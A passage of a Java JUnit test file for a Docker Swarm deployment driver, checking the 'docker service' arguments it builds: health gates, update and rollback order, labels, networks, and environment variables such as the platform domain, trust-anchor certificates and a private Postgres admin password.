package eu.wohlben.qits.deployments.swarmhost;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import eu.wohlben.qits.containers.driver.docker.ContainerProcess;
import eu.wohlben.qits.deployments.deployments.control.AccessShape;
import eu.wohlben.qits.deployments.deployments.control.PublicClaimTables;
import eu.wohlben.qits.deployments.deployments.control.DeclaredShape;
import eu.wohlben.qits.deployments.deployments.control.DeploymentDriver;
import eu.wohlben.qits.deployments.deployments.control.DeploymentExtrasSource;
import eu.wohlben.qits.deployments.deployments.control.ExtrasSnapshot;
import eu.wohlben.qits.deployments.deployments.control.HealthGate;
import eu.wohlben.qits.deployments.deployments.control.ResourceProvisioning;
import eu.wohlben.qits.deployments.deployments.control.ServiceExtras;
import eu.wohlben.qits.deployments.deployments.control.SettingsExtrasSource;
import eu.wohlben.qits.deployments.deployments.entity.PdSetting;
import eu.wohlben.qits.deployments.environments.error.BadRequestException;
import eu.wohlben.qits.trust.TrustAnchors;
import io.smallrye.config.PropertiesConfigSource;
import io.smallrye.config.SmallRyeConfigBuilder;
import java.io.IOException;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Clock;
import java.time.Duration;
import java.time.Instant;
import java.time.ZoneId;
import java.time.ZoneOffset;
import java.time.format.DateTimeFormatter;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Deque;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.atomic.AtomicReference;
import org.eclipse.microprofile.config.Config;
import org.junit.jupiter.api.Test;

/**
 * The {@code docker service} argv as assembled, and the verdicts read back out of it — plain JUnit
 * over a scripted process seam: the argv IS the contract with swarm, and asserting it needs no
 * swarm.
 *
 * <p><b>It is the whole of what a booted application no longer covers.</b> While a hand-rolled
 * replace lived above this seam, the {@code @QuarkusTest} flow tests drove that choreography for
 * real against a faked CLI. There is no choreography left — the whole membership is declared at
 * create time, the update policy IS the cutover, and {@code UpdateStatus} already says whether the
 * rollback happened — so what a deployment does to a daemon is settled here, one argv at a time.
 */
class SwarmDeploymentDriverTest {

  private static final String IMAGE = "qits-platform-artifacts:8080/qits/qits-gateway:abc1234";

  /**
   * The released coordinate this spec deploys. It reaches the extras read, which is addressed by
   * (application, environment, version) — so it is a value with a claim on it here rather than
   * scenery: {@code theExtrasAreAskedForThisDeploymentsOwnPlaceAndRelease} pins that the argv
   * builder hands the source the spec's own three and not something it derived.
   */
  private static final String VERSION = "2026.903.113443";

  /** When the scripted deployment issued its update — the qits-docs incident's own instant. */
  private static final Instant ISSUED = Instant.parse("2026-08-13T10:21:12.698Z");

  private static final DateTimeFormatter GO_TIME =
      DateTimeFormatter.ofPattern("uuuu-MM-dd HH:mm:ss.SSSSSSSSS");

  private ScriptedCli cli;

  /** A StartedAt as {@code service inspect --format} prints it: Go's own {@code time.Time}. */
  private static String stamp(Instant instant) {
    return GO_TIME.format(instant.atOffset(ZoneOffset.UTC)) + " +0000 UTC";
  }

  /**
   * A driver that has just updated {@code dev-qits-gateway} at {@link #ISSUED} — which is what
   * makes the difference between this deployment's UpdateStatus and the previous one's readable.
   */
  private SwarmDeploymentDriver driverThatIssuedAnUpdate() {
    SwarmDeploymentDriver driver = driver();
    driver.clock = Clock.fixed(ISSUED, ZoneOffset.UTC);
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, driver.apply(spec()).outcome());
    return driver;
  }

  private SwarmDeploymentDriver driver() {
    return driver(Map.of());
  }

  private SwarmDeploymentDriver driver(Map<String, String> properties) {
    // The extras as one snapshot states them, which is what every argv assertion below is about.
    // The grammar is ServiceExtras' whatever the source; the settings store renders only env.<KEY>
    // (SettingsExtrasSource), and the indexed families stay parsed and pinned here.
    Config snapshot =
        new SmallRyeConfigBuilder()
            .withSources(new PropertiesConfigSource(properties, "test", 100))
            .build();
    return driver((application, environmentName) -> snapshot);
  }

  private SwarmDeploymentDriver driver(DeploymentExtrasSource extras) {
    return configure(new SwarmDeploymentDriver(), extras);
  }

  /** {@code driver} wired as every test's — the subclass hook a refusal test needs. */
  private SwarmDeploymentDriver configure(
      SwarmDeploymentDriver driver, DeploymentExtrasSource extras) {
    driver.extrasSource = extras;
    driver.runtime = "docker";
    driver.healthIntervalSeconds = 3;
    driver.healthRetries = 3;
    driver.healthStartPeriodSeconds = 60;
    driver.selfMoveTimeout = java.time.Duration.ofMinutes(10);
    driver.updateMonitorSeconds = 60;
    driver.flatNetwork = "qits-net";
    driver.privateNetwork = "qits-private";
    driver.privateNetworkSubnet = "10.231.0.0/20";
    driver.outputMaxChars = 65536;
    // The SHIPPED state: `qits.deployments.platform-domain` defaults to empty and SmallRye reads an
    // empty value as absent, so an installation that has not stated its domain hands the driver
    // nothing. Every other test in this class therefore asserts the argv of a platform that states
    // no domain, which is the argv byte for byte as it was before the key existed.
    driver.platformDomain = Optional.empty();
    // The shipped `qits.deployments.qits-port`: what ${QITS_PORT} in a declared publish becomes.
    driver.qitsPort = 8080;
    // The resolver preference (qits-2304). Shipped it is qits-dns alone (qits-3261); the suite
    // keeps two names so the walk past an absent first one stays tested. The names are only
    // configuration here. No test scripts the first one unless it is about it, so its `service ls`
    // answers nothing and every lookup falls through to the second. The resolv.conf is the suite's
    // own: no lookup gets that far unless a test scripts a resolver, so every other argv is
    // unchanged.
    driver.resolverApplications = Optional.of(List.of("qits-edge-overlay", "qits-edge-private"));
    driver.resolvConf = resolvConf("nameserver 127.0.0.11\n").toString();
    cli = new ScriptedCli();
    driver.scriptCli(cli);
    return driver;
  }

  /**
   * An application, asked for the docker-shaped membership the state machine computes without
   * knowing who runs it: its own network first, then the legacy one and its bundle.
   *
   * <p><b>There is one shape here now, and that is the whole of what the plane's deletion did to
   * this fixture.</b> Every overload used to take a {@code PdDeploymentTarget} and branch on it,
   * because a PLATFORM service was a second shape — a bare deployment name, a bare wire alias, and
   * the {@code qits-platform} overlay beside the flat one. The enum is deleted, and with it the
   * question: every service is an environment service in the one tier, so the fixture always
   * produces what the {@code platform == false} arm used to produce and nothing branches on
   * anything.
   */
  private DeploymentDriver.ServiceSpec spec() {
    return spec(DeploymentDriver.UpdateOrder.START_FIRST, List.of());
  }

  private DeploymentDriver.ServiceSpec spec(
      DeploymentDriver.UpdateOrder order, List<DeploymentDriver.ResourceBinding> resources) {
    return spec(order, DeploymentDriver.PublishMode.HOST, resources);
  }

  private DeploymentDriver.ServiceSpec spec(
      DeploymentDriver.UpdateOrder order,
      DeploymentDriver.PublishMode publishMode,
      List<DeploymentDriver.ResourceBinding> resources) {
    return spec(order, publishMode, resources, List.of());
  }

  /** The same application, having declared volumes of its own in its {@code deployments.yml}. */
  private DeploymentDriver.ServiceSpec spec(List<DeploymentDriver.VolumeMount> volumes) {
    return spec(
        DeploymentDriver.UpdateOrder.START_FIRST,
        DeploymentDriver.PublishMode.HOST,
        List.of(),
        volumes);
  }

  private DeploymentDriver.ServiceSpec spec(
      DeploymentDriver.UpdateOrder order,
      DeploymentDriver.PublishMode publishMode,
      List<DeploymentDriver.ResourceBinding> resources,
      List<DeploymentDriver.VolumeMount> volumes) {
    // EVERY SERVICE CARRIES THE TIER, and now nothing carries anything else. A platform service was
    // already deployed into the designated environment, so its spec named a tier exactly as this
    // one does; what was the plane's own — the unqualified `qits-pd-<app>-<id8>` deployment name,
    // the bare `<app>` wire alias and the `qits-platform` overlay — is simply gone, because there
    // is no plane to be the exception.
    return new DeploymentDriver.ServiceSpec(
        "env-id",
        "dev",
        "app-id",
        "qits-gateway",
        "dep-id",
        "abc1234",
        VERSION,
        "qits-pd-dev-qits-gateway-dep",
        "dev-qits-gateway",
        List.of("qits-env-dev-qits-gateway", "qits-net", "qits-env-dev"),
        IMAGE,
        "/q/health/ready",
        null,
        true,
        order,
        publishMode,
        resources,
        volumes);
  }

  @Test
  void theServiceIsNamedAfterTheWireAliasBecauseTheNameIsTheAddress() {
    // container_name does not exist under swarm, so the service name IS what peers resolve — and
    // therefore what the deployment row records and every later question asks about.
    //
    // There was a second assertion here and it was the plane's: a PLATFORM spec answered with the
    // bare `qits-gateway`, because one instance served every tier and a consumer had to be able to
    // reach it without knowing which tier it ran in. The plane is deleted, so there is no second
    // answer to assert — `nameOf` is the wire alias and the wire alias is `<env>-<app>`, always.
    // The nine services that were the plane are being renamed `qits-ci` -> `dev-qits-ci` for
    // exactly this reason, and the qualified name was granted as an extra alias one release earlier
    // so no peer would be left dialling a name nothing answers to while that happened.
    assertEquals("dev-qits-gateway", driver().nameOf(spec()));
  }

  @Test
  void aFreshServiceDeclaresItsWholeMembershipTheHealthGateAndTheUpdatePolicy() {
    List<String> argv = driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertEquals(List.of("docker", "service", "create", "--detach"), argv.subList(0, 4));
    assertTrue(argv.containsAll(List.of("--name", "dev-qits-gateway")));
    assertTrue(argv.containsAll(List.of("--replicas", "1")));
    // The seed's qits/* tags exist on this host and in no registry, so nothing may try to resolve
    // them to a digest.
    assertTrue(argv.contains("--no-resolve-image"));
    assertTrue(argv.containsAll(List.of("--network", "qits-net")));
    assertTrue(argv.containsAll(List.of("--restart-condition", "any")));
    // PID 1 has to be an init that reaps orphans, or a detached `git maintenance` grandchild
    // accumulates as a zombie for as long as the service runs (qits-1066).
    assertTrue(argv.contains("--init"), argv.toString());
    // The gate is docker's own healthcheck, enforced inside the container.
    assertTrue(argv.contains("curl -fsS http://localhost:8080/q/health/ready || exit 1"));
    assertTrue(argv.containsAll(List.of("--health-interval", "3s")));
    assertTrue(argv.containsAll(List.of("--health-retries", "3")));
    // 60s of grace, measured against qits-projects' ~45s worst-case boot rather than derived.
    assertTrue(argv.containsAll(List.of("--health-start-period", "60s")));
    // ...and the cutover is five flags rather than four hundred lines.
    assertTrue(argv.containsAll(List.of("--update-order", "start-first")));
    // The way back overlaps exactly as the way forward does: docker's default rollback order is
    // stop-first, which would leave no task serving while a failed start-first update reverts.
    assertTrue(argv.containsAll(List.of("--rollback-order", "start-first")), argv.toString());
    // The other half of the same window: the monitor moves with the start period or the raise only
    // changes which of the two binds.
    assertTrue(argv.containsAll(List.of("--update-monitor", "60s")));
    assertTrue(argv.containsAll(List.of("--update-failure-action", "rollback")));
    // The default when the repository names no stop_grace_period: applications drain in-flight
    // responses for up to 25s on SIGTERM (quarkus.shutdown.timeout=25s, qits-1117), and docker's
    // default 10s grace would SIGKILL them mid-drain.
    assertTrue(argv.containsAll(List.of("--stop-grace-period", "30s")));
    // The bookkeeping labels, on the service AND on its task container: everything that reads them
    // reads them by name and does not care what created them.
    assertTrue(argv.contains("qits.platform.deployments.environment=env-id"));
    assertTrue(argv.contains("qits.platform.deployments.application=app-id"));
    assertTrue(argv.contains("qits.platform.deployments.deployment=dep-id"));
    // There were six labels and there are five: `qits.platform.deployments.target` said which plane
    // a service was on, and a question with one answer is not worth a label. Its absence is
    // asserted rather than merely unasserted, because a label nothing writes but something still
    // FILTERS on is a teardown that reaps nothing — see the teardown test below.
    assertTrue(
        argv.stream().noneMatch(argument -> argument.startsWith("qits.platform.deployments.target")),
        "the plane is deleted, so nothing labels a service with one: " + argv);
    assertTrue(argv.contains("qits.platform.deployments.app-name=qits-gateway"));
    // The bookkeeping labels are a task label too; the placement and routing labels (qits-2174)
    // are the service's alone — see everyServiceIsLabelledWithItsPlacementAndRoutesOnTheServiceOnly.
    assertEquals(
        argv.stream().filter("--label"::equals).count()
            - SwarmDeploymentDriver.serviceLabels(spec(), List.of("qits-net")).size(),
        argv.stream().filter("--container-label"::equals).count(),
        "every bookkeeping label is a task label too: " + argv);
    assertTrue(argv.contains("QITS_ENVIRONMENT=dev"));
    assertTrue(argv.contains("QITS_APPLICATION=qits-gateway"));
    assertTrue(
        argv.contains(
            "OTEL_RESOURCE_ATTRIBUTES=service.version=abc1234"
                + ",deployment.environment.name=dev"
                + ",service.instance.id=dev-qits-gateway"));
    // The image is the last token: the entrypoint is the image's own, with no command appended.
    assertEquals(IMAGE, argv.get(argv.size() - 1));
  }

  @Test
  void theTopologyCollapsesToTheFlatOverlayAloneAndTheDeclaredSetIsWhatTheServiceGets() {
    // §4.1: every `service update --network-add` recreates the task, so a per-application network
    // per deployment would make one deployment a restart storm. What survives is the flat
    // attachable overlay.
    //
    // IT USED TO BE TWO OVERLAYS AND IT IS ONE. The second half of this test asserted that a
    // PLATFORM spec collapsed to `qits-net` AND `qits-platform` — the overlay that belonged to no
    // environment, which was the swarm spelling of "on every environment's networks". The plane is
    // deleted, so there is nothing for a second overlay to mean: every service is an environment
    // service in the one tier and joins the one network every service joins. The claim that
    // replaced it is the absence, asserted rather than left implicit, because a network the driver
    // still declared and nothing ever created would be a `service create` that fails outright.
    SwarmDeploymentDriver driver = driver();
    cli.script("--format {{.ID}}", result(1, "no such service"));

    driver.apply(spec());

    List<String> create = cli.matching("service create");
    assertEquals(
        List.of("--network", "qits-net"),
        networkArguments(create),
        "the flat overlay alone, and nothing else is declared: " + create);
    assertTrue(
        create.stream().noneMatch(argument -> argument.startsWith("qits-env-")),
        "no per-application or bundle network is declared: " + create);
    // Equality rather than a substring, deliberately: the image coordinate is served from
    // qits-platform-artifacts, so a `contains` here would match the last token of every create argv
    // and the assertion would be red for a reason that is not the plane.
    assertTrue(
        create.stream().noneMatch("qits-platform"::equals),
        "the plane's own overlay is not declared by anybody any more: " + create);
    assertTrue(
        cli.calls.stream()
            .noneMatch(argv -> String.join(" ", argv).contains("network create qits-platform")),
        "and nothing goes looking to create it either: " + cli.calls);
  }

  @Test
  void everyServiceCarriesTheTierInItsLabelsItsEnvironmentAndItsNameAndNoPlaneAnywhere() {
    // The whole of what the plane's deletion changed at the argv, in one place.
    //
    // The claim this replaces was `aPlatformServiceCarriesTheTierInItsLabelsAndItsEnvironmentAndNothingInItsNames`,
    // and it held three things at once: that a platform service DID carry the environment label and
    // QITS_ENVIRONMENT (V8's correction of an older design where it carried neither, which cost the
    // plane the ability to name its own install — no tier in its telemetry, no tier on the four
    // events a route table per environment is projected from, a resource registry keyed by an
    // absence); that it ALSO carried `qits.platform.deployments.target=platform`, which was what a
    // reader asked instead of "has no tier"; and that nothing about its NAMES was qualified by the
    // tier, because one instance served every tier and a consumer had to reach it without knowing
    // which one it ran in.
    //
    // Two of those three stopped being true, for one reason: there is no plane. The tier half
    // survives unchanged and is asserted here for EVERY service rather than as a platform
    // exception. The target label is gone, because a plane with one value is not a fact worth
    // labelling. And the names ARE tier-qualified now — a swarm service's name IS its address, and
    // the nine services that were the plane are being renamed `qits-ci` -> `dev-qits-ci`, which is
    // why the qualified name was granted as an extra network alias one release earlier: a dialer
    // could move onto it while the bare name went on answering.
    List<String> argv =
        driver().buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(argv.contains("qits.platform.deployments.environment=env-id"), argv.toString());
    assertTrue(argv.contains("QITS_ENVIRONMENT=dev"), argv.toString());
    assertTrue(
        argv.contains(
            "OTEL_RESOURCE_ATTRIBUTES=service.version=abc1234"
                + ",deployment.environment.name=dev"
                + ",service.instance.id=dev-qits-gateway"),
        "the telemetry names the tier AND the tier-qualified instance: " + argv);
    assertTrue(argv.containsAll(List.of("--name", "dev-qits-gateway")), argv.toString());
    // The absence, stated: no `target=` label at all, in either spelling it ever had.
    assertTrue(
        argv.stream().noneMatch(argument -> argument.startsWith("qits.platform.deployments.target")),
        "no service is labelled with a plane, because there is no plane: " + argv);
  }

  @Test
  void everyContainerIsTOLDThePlatformsDomainWhenTheInstallationHasStatedOne() {
    // The domain is ONE fact and the deployer is what hands it out. It used to be fanned out by the
    // bootstrap into five per-service composed spellings — the edge's ACME domain, the idp's cookie
    // domain, the two browser-host lists, the webauthn origins and the canonical origin — and two
    // of them diverged, which broke sign-in on the live platform. So it travels exactly the way
    // QITS_ENVIRONMENT does: written into every container, derived from by whoever needs a hostname.
    SwarmDeploymentDriver driver = driver();
    driver.platformDomain = Optional.of("wohlben.eu");

    List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

    assertTrue(create.contains("QITS_DOMAIN=wohlben.eu"), create.toString());
    // Beside the other two identity variables and not instead of one of them: this is a third fact
    // about where a container is, not a re-spelling of either.
    assertTrue(create.contains("QITS_ENVIRONMENT=dev"), create.toString());
    assertTrue(create.contains("QITS_APPLICATION=qits-gateway"), create.toString());

    // An update carries it too, or the domain would reach only services created after it shipped.
    SwarmDeploymentDriver updating = driver();
    updating.platformDomain = Optional.of("wohlben.eu");
    List<String> update = updating.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertTrue(update.containsAll(List.of("--env-add", "QITS_DOMAIN=wohlben.eu")), update.toString());
  }

  @Test
  void thePrivatePostgresIsHandedTheDeployersOwnAdminPasswordAndNothingElseIs() {
    // qits-2175: both servers share one admin credential, so the deployer initialises the private
    // one itself — POSTGRES_PASSWORD from qits.deployments.postgres.admin-password, for that
    // application alone. No settings row states it; a rule in code does.
    SwarmDeploymentDriver driver = driver();
    driver.postgresAdminPassword = Optional.of("the-admin-password");
    DeploymentDriver.ServiceSpec privatePostgres =
        new DeploymentDriver.ServiceSpec(
            "env-id",
            "dev",
            "app-id",
            ResourceProvisioning.PRIVATE_POSTGRES_APPLICATION,
            "dep-id",
            "abc1234",
            VERSION,
            "qits-pd-dev-qits-oci-postgresql-private-dep",
            "dev-qits-oci-postgresql-private",
            List.of("qits-private"),
            IMAGE,
            null,
            "pg_isready -U postgres",
            false,
            DeploymentDriver.UpdateOrder.STOP_FIRST,
            DeploymentDriver.PublishMode.HOST,
            List.of(),
            List.of());

    List<String> create =
        driver.buildCreateArgv(privatePostgres, "dev-qits-oci-postgresql-private", List.of("qits-private"));
    assertTrue(create.contains("POSTGRES_PASSWORD=the-admin-password"), create.toString());
    List<String> update = driver.buildUpdateArgv(privatePostgres, "dev-qits-oci-postgresql-private");
    assertTrue(
        update.containsAll(List.of("--env-add", "POSTGRES_PASSWORD=the-admin-password")),
        update.toString());

    List<String> other = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    assertTrue(
        other.stream().noneMatch(argument -> argument.startsWith("POSTGRES_PASSWORD")),
        "no other application is handed the admin password: " + other);
  }

  @Test
  void anInstallationThatHasStatedNoDomainWritesNOVARIABLEANDNOTANEMPTYONE() {
    // The shipped state, and the guard is QITS_ENVIRONMENT's one word further on: `QITS_DOMAIN=` is
    // WORSE than the variable's absence. A consumer reading an empty string has been told something
    // — an empty hostname — and composes nonsense out of it; a consumer finding nothing falls back
    // to the default it ships, which is what every service did before this line existed.
    //
    // Both arms are exercised, because they are different absences: Optional.empty() is the key
    // unset (what SmallRye hands back for the shipped empty default), and a blank string is a
    // deployment that stated the variable and left it empty.
    for (Optional<String> stated : List.of(Optional.<String>empty(), Optional.of("   "))) {
      SwarmDeploymentDriver driver = driver();
      driver.platformDomain = stated;

      List<String> argv = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));

      assertTrue(
          argv.stream().noneMatch(argument -> argument.startsWith("QITS_DOMAIN")),
          "no domain stated (" + stated + ") means no variable at all: " + argv);
      // …and the rest of the argv is untouched, which is what makes the absence free.
      assertTrue(argv.contains("QITS_ENVIRONMENT=dev"), argv.toString());
      assertTrue(argv.contains("QITS_APPLICATION=qits-gateway"), argv.toString());
    }
  }

  // --- QITS_TRUST_ANCHORS (epic qits-2524, qits-2633) ----------------------------------------------

  /** Two certificates as the CA publishes them, with base64 `=` padding on a line of its own. */
  private static final String BUNDLE =
      "-----BEGIN CERTIFICATE-----\n"
          + "MIIBszCCAVmgAwIBAgIUQ\n"
          + "mQ==\n"
          + "-----END CERTIFICATE-----\n"
          + "-----BEGIN CERTIFICATE-----\n"
          + "Zm9vYmFy\n"
          + "YQ=\n"
          + "-----END CERTIFICATE-----\n";

  private static final String ROTATED =
      "-----BEGIN CERTIFICATE-----\n" + "cm90YXRlZA==\n" + "-----END CERTIFICATE-----\n";

  /** A TrustAnchors holding whatever {@code held} holds — empty is "no bundle yet". */
  private static TrustAnchors anchors(AtomicReference<String> held) {
    return new TrustAnchors() {
      @Override
      public Optional<String> pem() {
        return Optional.ofNullable(held.get());
      }
    };
  }

  @Test
  void theVariableNameIsTheLibrarysAndTheDeployerOwnsIt() {
    assertEquals(TrustAnchors.ENV, DeploymentDriver.TRUST_ANCHORS_VARIABLE);
    assertTrue(DeploymentDriver.DEPLOYER_OWN_VARIABLES.contains("QITS_TRUST_ANCHORS"));
    assertTrue(driver().keptWhenUnstated("QITS_TRUST_ANCHORS"));
  }

  @Test
  void everyServiceIsHandedTheTrustAnchorsRightAfterTheDomainWhenABundleIsHeld() {
    SwarmDeploymentDriver driver = driver();
    driver.platformDomain = Optional.of("wohlben.eu");
    driver.trustAnchors = anchors(new AtomicReference<>(BUNDLE));

    // The create: one --env, the whole multi-line PEM as ONE argv element, right after the domain.
    List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
    int domain = create.indexOf("QITS_DOMAIN=wohlben.eu");
    assertTrue(domain > 0, create.toString());
    assertEquals("--env", create.get(domain + 1), create.toString());
    assertEquals("QITS_TRUST_ANCHORS=" + BUNDLE, create.get(domain + 2), create.toString());
    assertEquals(1, create.stream().filter(a -> a.startsWith("QITS_TRUST_ANCHORS=")).count());

    // The update restates it, so a service created before the bundle existed gets it on its next
    // deployment.
    List<String> update = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertTrue(
        update.containsAll(List.of("--env-add", "QITS_TRUST_ANCHORS=" + BUNDLE)), update.toString());

    // A variant, and the deployer's own self-update, the same.
    List<String> variant =
        driver.buildCreateArgv(
            variantSpec("qits-edge-private", "private"), "dev-qits-edge-private", List.of("qits-net"));
    assertTrue(variant.contains("QITS_TRUST_ANCHORS=" + BUNDLE), variant.toString());
    List<String> self =
        driver.buildSelfUpdateArgv(
            spec(), "dev-qits-gateway", List.of("qits-net"), SwarmDeploymentDriver.NOT_ASKED);
    assertTrue(
        self.containsAll(List.of("--env-add", "QITS_TRUST_ANCHORS=" + BUNDLE)), self.toString());

    // ...and the staged environment the settings preview reads says the same.
    assertTrue(
        driver.stagedEnvironment(spec(), false).contains("QITS_TRUST_ANCHORS=" + BUNDLE));
  }

  @Test
  void noBundleHeldMeansNoVariableAndNotAnEmptyOne() {
    for (TrustAnchors none :
        List.of(anchors(new AtomicReference<>()), anchors(new AtomicReference<>("  ")))) {
      SwarmDeploymentDriver driver = driver();
      driver.platformDomain = Optional.of("wohlben.eu");
      driver.trustAnchors = none;

      List<String> create = driver.buildCreateArgv(spec(), "dev-qits-gateway", List.of("qits-net"));
      List<String> update = driver.buildUpdateArgv(spec(), "dev-qits-gateway");

      assertTrue(
          create.stream().noneMatch(a -> a.startsWith("QITS_TRUST_ANCHORS")), create.toString());
      assertTrue(
          update.stream().noneMatch(a -> a.contains("QITS_TRUST_ANCHORS")), update.toString());
      assertTrue(create.contains("QITS_DOMAIN=wohlben.eu"), create.toString());
    }
  }

  @Test
  void aNewBundleAloneRollsNothing() {
    // The rule (qits-2633): a change of the bundle alone never recreates or rolls a running service.
    // The deployer has no loop that compares a live environment with a wanted one: a bundle that
    // moves issues no CLI call at all, and the next deployment that happens anyway restates it.
    AtomicReference<String> held = new AtomicReference<>(BUNDLE);
    SwarmDeploymentDriver driver = driver();
    driver.trustAnchors = anchors(held);

    held.set(ROTATED);

    assertTrue(cli.calls.isEmpty(), cli.calls.toString());
  }

  @Test
  void aServiceCarryingAnOlderBundleIsUpdatedInPlaceNeverRecreatedAndLosesNoFragmentOfIt() {
    // The live service carries the bundle it was created with; the deployer now holds another. The
    // deployment is an ordinary `service update` — the anchors decide no recreate — and its env diff
    // reads the multi-line PEM as ONE variable: a padding line like `mQ==` read as a variable
    // `mQ` would be --env-rm'd, and an --env-rm of a name that does not exist is a deployment the
    // CLI refuses.
    SwarmDeploymentDriver driver = driver();
    driver.trustAnchors = anchors(new AtomicReference<>(ROTATED));
    cli.script("--format {{.ID}} dev-qits-gateway", result(0, "svc123"));
    cli.script("--format {{.ID}} qits_dev-qits-gateway", result(1, "no such service"));
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QITS_ENVIRONMENT=dev\n"
                + "QITS_TRUST_ANCHORS="
                + BUNDLE
                + "\n"
                + "QITS_APPLICATION=qits-gateway\n"
                + "\n"));

    DeploymentDriver.ApplyResult applied = driver.apply(spec());

    assertEquals(DeploymentDriver.ApplyOutcome.APPLIED, applied.outcome(), applied.toString());
    assertTrue(cli.matching("service create").isEmpty(), "updated in place, not recreated");
    assertTrue(cli.matching("service rm").isEmpty(), "nothing removed");
    List<String> update = cli.matching("service update");
    assertTrue(
        update.containsAll(List.of("--env-add", "QITS_TRUST_ANCHORS=" + ROTATED)), update.toString());
    assertFalse(update.contains("--env-rm"), update.toString());

    // ...and a deployer that holds no bundle yet (a fresh boot before its first fetch) keeps the
    // live one rather than removing it.
    SwarmDeploymentDriver fresh = driver();
    fresh.trustAnchors = anchors(new AtomicReference<>());
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(0, "QITS_ENVIRONMENT=dev\nQITS_TRUST_ANCHORS=" + BUNDLE + "\n"));
    List<String> keeping = fresh.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertFalse(keeping.contains("--env-rm"), keeping.toString());
  }

  @Test
  void theLiveEnvironmentReadsAPemBundleAsOneVariable() {
    SwarmDeploymentDriver driver = driver();
    cli.script(
        SwarmDeploymentDriver.SPEC_ENV_FORMAT,
        result(
            0,
            "QITS_ENVIRONMENT=dev\nQITS_TRUST_ANCHORS="
                + BUNDLE
                + "\nQITS_APPLICATION=qits-gateway\n\n"));

    List<String> live = driver.liveEnvironment("dev-qits-gateway").orElseThrow();

    assertEquals(
        List.of(
            "QITS_ENVIRONMENT=dev",
            "QITS_TRUST_ANCHORS=" + BUNDLE,
            "QITS_APPLICATION=qits-gateway"),
        live);
  }

  /** {@link #spec()} deployed as the variant {@code variant} (qits-1976). */
  private DeploymentDriver.ServiceSpec variantSpec(String variant) {
    return variantSpec(spec().applicationName(), variant);
  }

  /**
   * {@link #spec()} deployed under its own application name, as the variant {@code variant}
   * (qits-1976) — the shape of a variant deployed from a main file's own image under a distinct
   * application, such as {@code qits-edge-private} deployed from qits-edge's spec (qits-2054).
   */
  private DeploymentDriver.ServiceSpec variantSpec(String applicationName, String variant) {
    DeploymentDriver.ServiceSpec main = spec();
    return new DeploymentDriver.ServiceSpec(
        main.environmentId(),
        main.environmentName(),
        main.applicationId(),
        applicationName,
        main.deploymentId(),
        main.commitSha(),
        main.version(),
        main.deploymentName(),
        main.wireAlias(),
        main.networks(),
        main.imageRef(),
        main.healthPath(),
        main.healthCmd(),
        main.availableOnEnv(),
        main.updateOrder(),
        main.publishMode(),
        main.resources(),
        main.volumes(),
        main.stopGracePeriod(),
        main.shape(),
        main.renamedFrom(),
        main.takesOverPredecessor(),
        main.exposure(),
        variant);
  }

  @Test
  void thePrivateEdgeIsMonitoredForAtLeastItsStartPeriodSoAnUnhealthyReleaseRollsBack() {
    // qits-2215: the private edge is healthy only once it holds a route table, so a release that
    // cannot load one must still be inside --update-monitor when its health check gives up, or swarm
    // calls the update complete and --update-failure-action rollback never fires.
    SwarmDeploymentDriver driver = driver();
    driver.healthStartPeriodSeconds = 120;
    DeploymentDriver.ServiceSpec edge = variantSpec("qits-edge-private", "private");

    List<String> create =
        driver.buildCreateArgv(edge, "dev-qits-edge-private", List.of("qits-private"));
    List<String> update = driver.buildUpdateArgv(edge, "dev-qits-edge-private");
    for (List<String> argv : List.of(create, update)) {
      assertTrue(argv.containsAll(List.of("--update-failure-action", "rollback")), argv.toString());
      assertTrue(argv.containsAll(List.of("--update-monitor", "120s")), argv.toString());
      assertTrue(argv.containsAll(List.of("--health-start-period", "120s")), argv.toString());
    }

    // The overlay edge (qits-2304) holds the private table the same way, so the same floor.
    List<String> overlay =
        driver.buildUpdateArgv(variantSpec("qits-edge-overlay", "overlay"), "dev-qits-edge-overlay");
    assertTrue(overlay.containsAll(List.of("--update-monitor", "120s")), overlay.toString());

    // A declared resolver (qits-3256, qits-dns) is floored the same way.
    List<String> resolver =
        driver.buildUpdateArgv(
            spec().withAccess(AccessShape.NONE.withDnsResolver(true)), "dev-qits-gateway");
    assertTrue(resolver.containsAll(List.of("--update-monitor", "120s")), resolver.toString());

    // Every other application keeps the configured monitor, whatever its start period.
    List<String> other = driver.buildUpdateArgv(spec(), "dev-qits-gateway");
    assertTrue(other.containsAll(List.of("--update-monitor", "60s")), other.toString());
    assertTrue(other.containsAll(List.of("--update-failure-action", "rollback")), other.toString());
  }

  @Test
  void aMonitorLongerThanThePrivateEdgesStartPeriodIsKept() {
    SwarmDeploymentDriver driver = driver();
    driver.updateMonitorSeconds = 90;

    List<String> update =
        driver.buildUpdateArgv(variantSpec("qits-edge-private", "private"), "dev-qits-edge-private");

    assertTrue(update.containsAll(List.of("--update-monitor", "90s")), update.toString());
    assertTrue(update.containsAll(List.of("--health-start-period", "60s")), update.toString());
  }

  @Test
  void aVariantsContainerIsToldWhichVariantItIsOnCreateAndOnUpdate() {
    // A variant gets no deployment settings (owner ruling, qits-1976): it derives its configuration
    // from its declaration, and the one fact it cannot derive is which variant it is.
    List<String> create =
